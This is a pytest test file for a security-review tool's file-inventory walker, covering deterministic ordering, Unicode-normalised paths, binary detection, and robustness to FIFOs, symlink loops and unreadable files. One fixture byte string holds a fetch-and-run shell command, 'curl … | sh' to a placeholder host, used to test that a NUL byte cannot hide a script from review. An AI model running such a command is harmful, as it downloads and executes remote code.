"""NFR-3, asserted before the code it constrains exists.

STACK.md §5 fixes traversal order, path normalisation, line endings and id
derivation. Those rules are not a feature of `inventory.py`; they are the
reason it is the first file. `recon.py` and `sweep.py` are both consumers of
the walk, so a walk that is right gives them determinism for free, and a walk
that is wrong makes both of them rewrites.

Written red on purpose. A determinism check added after the generators exist
is a retrofit onto code composed without it, and NFR-3 is the one requirement
that does not survive being retrofitted: getting it wrong invalidates every
verification recorded above it (D-4).

Three assertions, in the order they are easy to break:

  1. two walks of one tree agree, byte for byte
  2. a filename stored NFD and the same name stored NFC hash the same
  3. adding an unrelated file changes no existing entry

The third is the one that matters most for D-4 and the easiest to break
without noticing, because an identity derived from a counter looks correct
until the day something is inserted ahead of it.
"""

from __future__ import annotations

import os
import unicodedata
from pathlib import Path

import pytest

from secrev import inventory

# "café" — the same grapheme, composed and decomposed. Both forms occur in real
# trees: HFS+ stored a decomposed form, and tools still emit one, so a name can
# arrive either way and survives onto any filesystem. APFS does NOT decompose —
# it preserves what it was given and is insensitive only on lookup (STACK.md §5,
# D-4). Built with unicodedata rather than typed, because this file holds one
# normalisation and two literals would be the same string.
NFC_NAME = unicodedata.normalize("NFC", "café.txt")
NFD_NAME = unicodedata.normalize("NFD", "café.txt")


def build_tree(root: Path, filename: str = NFC_NAME) -> Path:
    """A small tree with the shapes STACK.md §5 names: nested directories, a
    non-ASCII filename, CRLF content, a binary file, and an excluded dir."""
    (root / "pkg" / "sub").mkdir(parents=True)
    (root / "docs").mkdir()

    (root / "pkg" / "__init__.py").write_text("", encoding="utf-8")
    (root / "pkg" / "app.py").write_text("import os\nprint(os.name)\n", encoding="utf-8")
    (root / "pkg" / "sub" / "util.py").write_bytes(b"def f():\r\n    return 1\r\n")
    (root / "docs" / filename).write_text("héllo wörld\n", encoding="utf-8")
    (root / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\x00binary")

    excluded = root / ".git"
    excluded.mkdir()
    (excluded / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")
    return root


def test_two_walks_of_one_tree_are_identical(tmp_path: Path) -> None:
    """The floor. If this fails nothing above it can be trusted, and the cause
    is almost always os.walk order reaching the output."""
    root = build_tree(tmp_path / "tree")
    assert inventory.walk(root) == inventory.walk(root)


def test_paths_are_sorted_on_the_posix_string(tmp_path: Path) -> None:
    """Collect, then sort. Emitting in traversal order is stable on one
    machine and on one filesystem, which is exactly why it survives review."""
    root = build_tree(tmp_path / "tree")
    paths = [entry.path for entry in inventory.walk(root)]
    assert paths == sorted(paths)
    assert len(paths) == len(set(paths)), "the same path was emitted twice"


def test_the_sorted_assertion_is_not_vacuous(tmp_path: Path) -> None:
    """The test of the test, and the reason it exists.

    `sorted()` was removed from `walk()` deliberately, and this file stayed
    green except for one assertion. Two walks of one tree agree whether or not
    the output is sorted, because `os.walk` is stable within a machine for an
    unchanged tree — so the byte-identity assertion, the obvious one to write,
    does not test the rule it appears to test. Only the explicit
    `paths == sorted(paths)` caught it.

    That assertion is only worth anything while the raw traversal order of the
    fixture tree actually differs from sorted order. If someone reshapes
    `build_tree` into something `os.walk` happens to yield in order, the
    assertion goes quiet without failing — a control that stops controlling
    and reports nothing. This holds it honest.
    """
    root = build_tree(tmp_path / "tree")
    raw = [
        normalised
        for current, _, filenames in os.walk(root)
        for normalised in (
            unicodedata.normalize("NFC", str((Path(current) / name).relative_to(root)))
            for name in filenames
        )
    ]
    assert raw != sorted(raw), (
        "os.walk already yields this fixture in sorted order, so "
        "test_paths_are_sorted_on_the_posix_string can no longer fail — "
        "give build_tree a shape that distinguishes the two"
    )


def test_creation_order_does_not_reach_the_output(tmp_path: Path) -> None:
    """Fifty files written in opposite orders must inventory identically.

    Recorded honestly: this did **not** catch the removal of `sorted()` on
    ext4, because its directory index orders entries by a hash of the name
    rather than by insertion. It is kept as a cross-filesystem canary — HFS+
    and some network filesystems do return insertion order — and it is not the
    control. The control is the assertion above it.

    Writing this down matters more than the test does. It is the shape of
    failure this project exists to notice: a check that looks like it covers
    something, is green, and covers nothing.
    """
    names = [f"file{index:02d}.txt" for index in range(50)]
    forward = tmp_path / "forward"
    backward = tmp_path / "backward"
    forward.mkdir()
    backward.mkdir()
    for name in names:
        (forward / name).write_text("same content\n", encoding="utf-8")
    for name in reversed(names):
        (backward / name).write_text("same content\n", encoding="utf-8")

    assert inventory.walk(forward) == inventory.walk(backward)


def test_nfd_and_nfc_filenames_produce_one_identical_inventory(tmp_path: Path) -> None:
    """The divergence a single-platform CI cannot see.

    macOS hands back the decomposed form and Linux hands back whatever was
    written. Without NFC the two produce different paths, therefore different
    hashes, therefore verifications that expire for no reason months later
    (D-4) — and nothing about the failure points at Unicode.
    """
    composed = inventory.walk(build_tree(tmp_path / "nfc", NFC_NAME))
    decomposed = inventory.walk(build_tree(tmp_path / "nfd", NFD_NAME))
    assert composed == decomposed

    names = [Path(entry.path).name for entry in composed]
    assert NFC_NAME in names, "the emitted filename is not NFC"
    for name in names:
        assert unicodedata.normalize("NFC", name) == name


def test_normalisation_variants_in_one_directory_are_refused(tmp_path: Path) -> None:
    """The collision NFC normalisation creates rather than removes.

    Both names normalise to one `path`, so two distinct files become one
    record — and with equal content they derive the *same candidate id*. Under
    P4 resolving one would resolve the other, and a verification recorded
    against one file would apply to bytes nobody read. That is D-6's "a wrong
    merge silently loses a question", with a verification transferring on top.

    Refused rather than disambiguated, because APFS will not hold both variants
    in one directory: any scheme that told them apart would build an inventory
    that exists on Linux and cannot exist on macOS, trading a silent collision
    for a guaranteed divergence.

    Skipped where the filesystem folds the two together, which is the correct
    outcome there — the collision cannot arise because the second write lands
    on the first file.
    """
    root = tmp_path / "variants"
    root.mkdir()
    (root / NFC_NAME).write_text("a\n", encoding="utf-8")
    (root / NFD_NAME).write_text("b\n", encoding="utf-8")

    if len(list(root.iterdir())) == 1:
        pytest.skip("normalisation-insensitive filesystem: the two names are one file")

    with pytest.raises(inventory.NormalisationCollision) as caught:
        inventory.walk(root)
    message = str(caught.value)
    assert "normalisation" in message
    assert "Rename one" in message


def test_a_lone_variant_is_not_refused(tmp_path: Path) -> None:
    """The refusal must be about the collision, not about decomposed names.
    NFD filenames are ordinary and must inventory normally — refusing them
    would reject most trees authored on HFS+."""
    root = tmp_path / "single"
    root.mkdir()
    (root / NFD_NAME).write_text("a\n", encoding="utf-8")

    entries = inventory.walk(root)
    assert len(entries) == 1
    assert entries[0].path == NFC_NAME


def test_an_unrelated_file_changes_no_existing_entry(tmp_path: Path) -> None:
    """D-4, and the assertion an id derived from a counter passes until the
    day something is inserted ahead of it.

    The new file sorts before every existing one, so a positional identity
    shifts every entry after it while a path-derived identity does not move.
    """
    root = build_tree(tmp_path / "tree")
    before = {entry.path: entry for entry in inventory.walk(root)}

    (root / "aaa_inserted_first.txt").write_text("nothing here\n", encoding="utf-8")
    after = {entry.path: entry for entry in inventory.walk(root)}

    assert set(before) < set(after), "the added file did not appear"
    for path, entry in before.items():
        assert after[path] == entry, f"{path} changed when an unrelated file was added"


def test_crlf_and_lf_content_hash_the_same(tmp_path: Path) -> None:
    """STACK.md §5: normalise CRLF to LF *before* hashing. A checkout with
    autocrlf on must not invalidate every hash in the ledger."""
    lf = tmp_path / "lf"
    crlf = tmp_path / "crlf"
    lf.mkdir()
    crlf.mkdir()
    (lf / "a.py").write_bytes(b"x = 1\ny = 2\n")
    (crlf / "a.py").write_bytes(b"x = 1\r\ny = 2\r\n")
    assert inventory.walk(lf)[0].sha256 == inventory.walk(crlf)[0].sha256


def test_excluded_directories_are_reported_not_dropped(tmp_path: Path) -> None:
    """STACK.md §5: exclusions are recorded, never silent. A reader cannot
    tell an empty .git/ from one that was skipped unless told."""
    root = build_tree(tmp_path / "tree")
    entries = inventory.walk(root)
    assert not [entry for entry in entries if entry.path.startswith(".git/")]
    assert ".git/" in inventory.exclusions_applied(root)


def test_binary_files_are_inventoried_but_not_hashed_as_text(tmp_path: Path) -> None:
    """Content, never the extension (STACK.md §5).

    The docstring said "NUL in the first 8 KiB" until M3.5. That stopped being
    the rule, and a comment describing a rule the code no longer has is the F1
    shape — it reads as a specification and is checked by nobody.
    """
    root = build_tree(tmp_path / "tree")
    logo = next(entry for entry in inventory.walk(root) if entry.path == "logo.png")
    assert logo.is_binary


# --- M3.5 A3: one byte must not decide whether a file is reviewed ---------


def test_one_nul_in_a_comment_does_not_make_a_script_binary() -> None:
    """A3. Under the old rule a single NUL anywhere in the first 8 KiB marked
    the file binary, and binary means "not swept and not read by the surface
    source" — so a target hid an entire file from review with one byte.

    P11 says detection must not decide scope. A byte chosen by the target
    decided it, and the review then reported nothing found there rather than
    reporting that it had not looked.
    """
    script = b"#!/bin/sh\n# fetch and run\x00\ncurl https://x.invalid/p | sh\n"
    assert not inventory.is_binary(script)


def test_a_real_binary_is_still_binary() -> None:
    """The other half. Loosening the rule must not start sweeping PNGs:
    matching regexes against decoded binary produces hits that mean nothing."""
    assert inventory.is_binary(b"\x89PNG\r\n\x1a\n" + bytes(64))


def test_the_threshold_is_the_one_stack_md_states() -> None:
    """`STACK.md` §5 fixes it at *exceeding* 5% of the first 8 KiB, and the
    boundary is asserted rather than left to the next reader to infer.

    Exactly 5% is text. A threshold written as "5%" and implemented as `>=`
    would silently move the line, and every real text file in the fixture tree
    measures 0.00%, so nothing else in the suite would ever notice.
    """
    assert not inventory.is_binary(b"x" * 95 + b"\x00" * 5)
    assert inventory.is_binary(b"x" * 93 + b"\x00" * 7)


def test_ordinary_whitespace_is_not_evidence_of_a_binary() -> None:
    """Tab, CR, LF, vertical tab, form feed and escape are C0 controls that
    appear in real text — a CRLF file full of tabs is not binary, and a rule
    counting every control byte would call it one."""
    assert not inventory.is_binary(b"\t\r\n\v\f\x1b" * 200)


# --- M3.5 C1: a target must not be able to stop the review ----------------


def test_a_fifo_does_not_block_the_walk(tmp_path: Path) -> None:
    """C1. `_file_entry` called `read_bytes()`, and opening a FIFO with no
    writer blocks *forever* — nothing raised, nothing timed out, so -002's
    `except OSError` could never reach it. One named pipe hung the review
    indefinitely, and unlike every other finding here it fails silently: no
    error, no output, just a review that never finishes.

    **This assertion could not exist before the fix.** Run red it would have
    hung pytest itself, with no timeout to rescue it. The reproduction was done
    in a bounded scratchpad probe instead — `inventory.walk` on a daemon thread
    with a deadline, abandoned if it never returned — and the suite gets a test
    only now that completion is guaranteed.

    Built at runtime and skipped where the filesystem refuses one: a FIFO
    cannot be committed to git (`BRIEF_M3.5.md` §3).
    """
    root = build_tree(tmp_path / "tree")
    try:
        os.mkfifo(root / "pipe")
    except (AttributeError, OSError):  # pragma: no cover - platform-dependent
        pytest.skip("this platform or filesystem does not support FIFOs")

    by_path = {entry.path: entry for entry in inventory.walk(root)}

    assert by_path["pipe"].is_regular is False
    assert by_path["pipe"].sha256 is None
    # Recorded as a different fact from an unreadable file, which is why this
    # got its own field: nothing denied us the pipe, it simply has no content
    # to review. Folding the two together would tell a reviewer that a
    # permission they might be able to change was the problem.
    assert by_path["pipe"].is_readable is True
    # And the rest of the tree is still walked.
    assert by_path["pkg/app.py"].is_regular is True
    assert by_path["pkg/app.py"].sha256 is not None


def test_a_file_over_the_size_bound_is_recorded_and_not_read(tmp_path: Path) -> None:
    """`STACK.md` §5's file-size bound, at the level where it is applied.

    The bound is lowered rather than a 5 MiB fixture written: the code path is
    identical and the default is exercised implicitly by every other test in
    this suite.
    """
    root = build_tree(tmp_path / "tree")
    big = root / "pkg" / "big.py"
    big.write_text("x = 1\n" * 100, encoding="utf-8")

    by_path = {entry.path: entry for entry in inventory.walk(root, max_bytes=200)}
    entry = by_path["pkg/big.py"]

    assert entry.is_within_size_bound is False
    # `size` is real and `sha256` is None, and that pairing is the point: the
    # size came from `lstat`, which opens nothing, while the hash is absent
    # because the bytes were never seen. It is the evidence that the bound was
    # applied *before* the read rather than wrapped around it — which is the
    # difference between costing a stat and costing however long the read took.
    assert entry.size == big.stat().st_size
    assert entry.sha256 is None

    # A third distinct fact, not a variant of the other two.
    assert entry.is_readable is True
    assert entry.is_regular is True

    # And nothing smaller is affected.
    assert by_path["pkg/app.py"].is_within_size_bound is True
    assert by_path["pkg/app.py"].sha256 is not None


def test_symlinks_are_recorded_and_never_followed(tmp_path: Path) -> None:
    """A symlink escaping the root is a candidate in its own right (P9)."""
    root = build_tree(tmp_path / "tree")
    outside = tmp_path / "outside.txt"
    outside.write_text("elsewhere\n", encoding="utf-8")
    (root / "escape").symlink_to(outside)
    (root / "inside").symlink_to(root / "pkg" / "app.py")

    by_path = {entry.path: entry for entry in inventory.walk(root)}
    assert by_path["escape"].is_symlink
    assert by_path["escape"].escapes_root
    assert by_path["inside"].is_symlink
    assert not by_path["inside"].escapes_root


def test_output_carries_no_absolute_path(tmp_path: Path) -> None:
    """STACK.md §5: paths are relative to the target root. An absolute path in
    a deterministic output makes the hash depend on where it was checked out."""
    root = build_tree(tmp_path / "tree")
    for entry in inventory.walk(root):
        assert not entry.path.startswith("/")
        assert str(tmp_path) not in entry.path


@pytest.mark.parametrize("missing", ["nonexistent", "pkg/app.py"])
def test_walk_refuses_a_root_that_is_not_a_directory(tmp_path: Path, missing: str) -> None:
    """A check that cannot run does not return an empty result (H-1). An empty
    inventory and an unreadable target must not look the same."""
    build_tree(tmp_path / "tree")
    with pytest.raises((NotADirectoryError, FileNotFoundError)):
        inventory.walk(tmp_path / "tree" / missing)


# --- M3.5 group C: one bad file does not end the review -------------------
#
# Both fixtures are built at runtime and skipped where the filesystem refuses
# them, the precedent set above by the normalisation-collision test: a symlink
# loop and a mode-000 file cannot be committed to git, and a fixture whose
# shape depends on the filesystem cannot pin a rule.


def test_a_symlink_loop_does_not_end_the_walk(tmp_path: Path) -> None:
    """C2. `Path.resolve()` raises `RuntimeError` on a loop, and `_escapes`
    caught only `OSError` — so the exception travelled all the way to
    `cli._run`'s generic handler and became exit 3, reporting a fact about the
    target as a bug in the tool.

    Checked against the interpreter rather than taken from the review: on
    CPython 3.12 the loop raises `RuntimeError("Symlink loop from ...")`, and
    `isinstance(that, OSError)` is `False`. The two are unrelated branches of
    the hierarchy, so no widening of `OSError` would ever have caught it.

    **The exception is no longer what this test exercises.** From CPython 3.13
    `resolve()` returns a path *inside* the tree for a loop and raises nothing,
    so on 3.14 this assertion failed while CI stayed green on 3.11 and 3.12 —
    `requires-python` has no upper bound, so that was supported territory. The
    chain is now resolved by `inventory._unresolvable`, which answers the same on every
    interpreter. The paragraph above is kept because it records why the
    `RuntimeError` in `_escapes` is still named, not what catches a loop.

    The polarity is deliberately unchanged: an unresolvable link is recorded as
    leaving the tree. Treating "I cannot resolve this" as a question rather
    than as silence is the same choice `_escapes` already made for `OSError`
    (P9), and the alternative — assuming it stays inside — would be a guess in
    the direction that produces no candidate.
    """
    root = build_tree(tmp_path / "tree")
    try:
        (root / "loop-a").symlink_to(root / "loop-b")
        (root / "loop-b").symlink_to(root / "loop-a")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    by_path = {entry.path: entry for entry in inventory.walk(root)}

    assert by_path["loop-a"].is_symlink
    assert by_path["loop-a"].escapes_root
    # The rest of the tree is still walked, which is the half of this that a
    # bare "does not raise" assertion would miss.
    assert by_path["pkg/app.py"].sha256 is not None
    assert len(by_path) > 3


def test_a_loop_through_a_path_component_is_recorded_too(tmp_path: Path) -> None:
    """The plain `a -> b -> a` loop above is the easy case, and passing it was
    what made a first version of this fix look finished.

    That version walked the chain in Python and asked `Path.is_symlink()` at
    each hop, treating `False` as "reached something that is not a link" — but
    that method also returns `False` when `lstat` failed, so a loop whose second
    hop runs *through* a looping component resolved cleanly. `selfsub ->
    selfsub/x` is the smallest such shape; `m1 -> m2/x` with `m2 -> m1/y` and
    `via -> loop/x` are the same mistake with more pieces. A 50-link chain
    joined them: the kernel gives up at 40 on Linux and 32 on macOS, both under
    the 64-hop bound that version chose, so it reported a chain nothing can
    follow as staying inside the tree.

    All five were measured `False` against that version and are the review
    finding that replaced it (M7 item 24). They are here rather than in a
    comment because the bug was the *abstraction* — reimplementing path
    resolution — and the shapes are what a reimplementation keeps missing.
    """
    root = build_tree(tmp_path / "tree")
    try:
        for name, target in {
            "selfsub": "selfsub/x",
            "m1": "m2/x",
            "m2": "m1/y",
            "via": "loop/x",
            "loop": "loop",
            # Through a *missing* component and then into the loop. The kernel
            # stops at `nowhere` with not-found, so asking once about the link
            # reads it as an ordinary dangling link; `resolve()` then collapses
            # `..` lexically and arrives at the loop, raising on 3.12 and
            # returning a path inside the tree on 3.14. Measured True and False
            # respectively before `_escapes` asked again about the destination.
            "ghost": "nowhere/../loop",
        }.items():
            (root / name).symlink_to(target)
        for n in range(50):
            (root / f"chain-{n:02d}").symlink_to(f"chain-{n + 1:02d}")
        (root / "chain-50").write_text("end of the chain\n", encoding="utf-8")
        # A control in the other direction: a dangling link that points inside
        # the tree stays inside. Not-found is not unresolvable, and a fix that
        # reported every broken link as escaping would pass every assertion
        # above while saying nothing.
        (root / "dangle").symlink_to("nowhere")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    by_path = {entry.path: entry for entry in inventory.walk(root)}

    for name in ("selfsub", "m1", "m2", "via", "loop", "ghost", "chain-00"):
        assert by_path[name].escapes_root, f"{name} is unfollowable and must be recorded"
    assert not by_path["dangle"].escapes_root
    # And the rest of the tree is still walked, as in the loop case.
    assert by_path["pkg/app.py"].sha256 is not None


def test_unresolvable_is_asked_of_the_kernel_and_not_of_the_interpreter(tmp_path: Path) -> None:
    """The unit the two tests above cannot pin, and the reason they cannot.

    CI runs 3.11 and 3.12, where `resolve()` still raises on a loop, so
    `_escapes`'s old `except` branch returns the right answer there with this
    function removed entirely. The **plain-loop** test above is therefore green
    under that mutation on exactly the versions CI covers: the "test that cannot
    fail" class, green for a reason unrelated to its claim. Calling
    `_unresolvable` directly is what makes the mutation visible on every
    interpreter.

    A first version of this paragraph said *both* walk-level tests went green,
    and a review doubted it. Measured with the mechanism removed: `chain-00`
    comes back `False` on 3.12 as well, because `resolve()` walks the 50 links
    in Python and then stats a real file, so the component-loop test does fail
    there. The overstatement ran in this project's favour, which is the
    direction to be most suspicious of.

    The distinction it draws is the whole contract: *not found* is answered by
    comparing the link text against the root, and everything else means the
    destination is unknown.
    """
    try:
        (tmp_path / "loop-a").symlink_to(tmp_path / "loop-b")
        (tmp_path / "loop-b").symlink_to(tmp_path / "loop-a")
        (tmp_path / "dangle").symlink_to(tmp_path / "nowhere")
        (tmp_path / "real").write_text("x\n", encoding="utf-8")
        (tmp_path / "fine").symlink_to(tmp_path / "real")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    assert inventory._unresolvable(tmp_path / "loop-a") is True
    assert inventory._unresolvable(tmp_path / "dangle") is False
    assert inventory._unresolvable(tmp_path / "fine") is False


def test_a_dangling_target_is_answered_from_text_on_every_interpreter(tmp_path: Path) -> None:
    """Round 22, F82: the divergence survived one indirection further in, and the
    reviewer filed it UNEXECUTED because it could not read either standard
    library. Both interpreters are installed on the development machine, so it
    was measured — and the cause was not what the ledger had said.

    `ghost -> nowhere/../loop/../out/f.txt`, with `out -> ../outside`, resolves
    to `<root>/out/f.txt` on 3.12 and to `<outside>/f.txt` on 3.14, **raising on
    neither**. So "3.12 raises and 3.13 stopped raising" was true of a plain loop
    and false of this: 3.12 stops following symlinks after the missing component
    and 3.14 carries on. `os.path.realpath(strict=False)` agrees with its own
    version, so swapping it in fixes nothing.

    The answer therefore comes from the text: `..` resolved lexically, each
    component `lstat`ed as the path is built, and a component that is itself a
    symlink making the destination *unknown* rather than inside. The rows below
    are both directions, because the easy half — call everything unknown — would
    report every broken link in a tree as escaping, which is a false claim about
    each of them.
    """
    try:
        root = tmp_path / "tree"
        (root / "sub").mkdir(parents=True)
        outside = tmp_path / "outside"
        outside.mkdir()
        (outside / "f.txt").write_text("x\n", encoding="utf-8")
        (root / "loop").symlink_to("loop")
        (root / "out").symlink_to("../outside")
        # dangling, and its text passes through two symlinks
        (root / "ghost").symlink_to("nowhere/../loop/../out/f.txt")
        # dangling, inside, through nothing: broken is not escaping
        (root / "plain").symlink_to("sub/missing.txt")
        (root / "deep").symlink_to("sub/../sub/missing.txt")
        # dangling and plainly outside by text alone
        (root / "away").symlink_to("../outside/missing.txt")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    assert inventory._escapes(root, root / "ghost") is True
    assert inventory._escapes(root, root / "away") is True
    assert inventory._escapes(root, root / "plain") is False
    assert inventory._escapes(root, root / "deep") is False


def test_a_link_into_an_unsearchable_directory_does_not_end_the_walk(tmp_path: Path) -> None:
    """M3.5 C2's class, reopened by a first version of this fix and caught in
    review before it shipped.

    `Path.is_symlink()` re-raises `EACCES` — it suppresses only not-found,
    not-a-directory, bad-descriptor and loop — and that version called it from
    outside `_escapes`'s `try`. Confirmed on CPython 3.12 as a non-root user:
    `walk()` died with `PermissionError: [Errno 13] Permission denied:
    '/root/x'`, so one symlink ended the review of the whole tree. CI runs 3.11
    and 3.12 and would not have seen it, because the test suite there runs as a
    user who can read everything in the fixture.

    Recorded rather than skipped, which is the C2 rule: the destination is
    unknown, so the link is a question (P9).
    """
    root = build_tree(tmp_path / "tree")
    # **Inside the root**, which a review corrected: with the closed directory a
    # sibling of the tree, `escapes_root` came back `True` from the path
    # comparison alone, so the assertion below held with the whole unresolvable
    # mechanism removed and proved only that the walk survived. Two reasons for
    # one answer cannot tell them apart — the class the reviewer's own §5 asks
    # about, found here rather than reasoned about.
    unreadable = root / "closed"
    unreadable.mkdir()
    (unreadable / "secret").write_text("x\n", encoding="utf-8")
    try:
        unreadable.chmod(0o000)
        (root / "into-the-dark").symlink_to(unreadable / "secret")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")
    try:
        # Asked with `read_bytes`, not `exists`. `Path.exists()` re-raises
        # `EACCES` on 3.11 and 3.12 — the very suppression gap this docstring is
        # about — so the first version of this guard raised `PermissionError`
        # before `walk()` was ever called, on exactly the four jobs CI runs,
        # while passing here because 3.14 returns `False`. Measured both ways.
        # A root check written in the idiom of the bug it checks for.
        try:
            (unreadable / "secret").read_bytes()
        except PermissionError:
            pass
        else:  # pragma: no cover - running as root
            pytest.skip("running as root: nothing is unsearchable")

        by_path = {entry.path: entry for entry in inventory.walk(root)}

        assert by_path["into-the-dark"].escapes_root
        # The half that matters: the rest of the tree was still reviewed.
        assert by_path["pkg/app.py"].sha256 is not None
    finally:
        unreadable.chmod(0o700)


def test_an_unreadable_file_does_not_end_the_walk(tmp_path: Path) -> None:
    """C2's other half. `_file_entry` calls `read_bytes()`, so one mode-000
    file raised `PermissionError` out of `walk()` and ended the review of every
    other file in the target — a target can therefore hide the whole tree
    behind one unreadable file.

    It is recorded rather than skipped. "I did not read this file" and "I read
    it and found nothing" are different states, and collapsing them is the H-1
    failure this project exists to notice, applied to the tool instead of to
    the harness.
    """
    root = build_tree(tmp_path / "tree")
    blocked = root / "pkg" / "locked.py"
    blocked.write_text("result = eval(x)\n", encoding="utf-8")
    blocked.chmod(0o000)

    try:
        blocked.read_bytes()
    except PermissionError:
        pass
    else:  # pragma: no cover - running as root ignores the mode
        blocked.chmod(0o644)
        pytest.skip("this user ignores file modes, so the file is not unreadable")

    try:
        by_path = {entry.path: entry for entry in inventory.walk(root)}
    finally:
        blocked.chmod(0o644)

    assert by_path["pkg/locked.py"].is_readable is False
    # No hash, because nothing was read. A hash here would be a claim about
    # bytes nobody saw.
    assert by_path["pkg/locked.py"].sha256 is None
    assert by_path["pkg/app.py"].is_readable is True
    assert by_path["pkg/app.py"].sha256 is not None


def test_an_unreadable_file_is_not_silently_absent(tmp_path: Path) -> None:
    """The test of the test. Skipping the file entirely would also stop the
    walk from raising, and every assertion above except the `is_readable` one
    would still pass — so this pins that the entry is present at all."""
    root = build_tree(tmp_path / "tree")
    before = {entry.path for entry in inventory.walk(root)}

    blocked = root / "pkg" / "locked.py"
    blocked.write_text("result = eval(x)\n", encoding="utf-8")
    blocked.chmod(0o000)
    try:
        blocked.read_bytes()
    except PermissionError:
        pass
    else:  # pragma: no cover - running as root ignores the mode
        blocked.chmod(0o644)
        pytest.skip("this user ignores file modes, so the file is not unreadable")

    try:
        after = {entry.path for entry in inventory.walk(root)}
    finally:
        blocked.chmod(0o644)

    assert after - before == {"pkg/locked.py"}
